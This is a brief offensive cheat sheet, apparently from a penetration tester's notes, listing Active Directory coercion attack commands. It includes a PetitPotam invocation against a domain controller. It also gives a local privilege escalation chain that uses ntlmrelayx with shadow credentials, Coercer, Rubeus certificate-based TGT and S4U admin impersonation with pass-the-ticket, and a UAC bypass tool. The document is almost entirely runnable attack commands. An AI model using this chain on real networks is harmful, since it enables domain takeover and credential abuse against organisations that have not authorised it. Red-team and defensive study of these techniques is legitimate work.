Different coerce methods in AD

```bash
# Petitpotam
python3 PetitPotam.py -u username -p password -d domain.local ca02.domain.local dc-name

```

SELF Coerce LPE from Windows machine
```bash
.\ntlmrelayx.exe -t ldaps://dc01.domain.local --no-smb-server --shadow-credentials --shadow-target 'ws-536$'
.\coercer.exe -d domain.local -u pentester -p Qwerty123 -wh localhost -t ws-536
.\Rubeus.exe purge
.\Rubeus.exe asktgt /user:ws-536$ /certificate:G4LrRzpE.pfx /password:jXTIRX0oywZFQM9u52DM /domain:domain.local /nowrap
.\Rubeus.exe s4u /self /user:ws-536$ /impersonateuser:admin /altservice:host/ws-536 /ptt /ticket:<base64>
SCMUACBypass.exe
```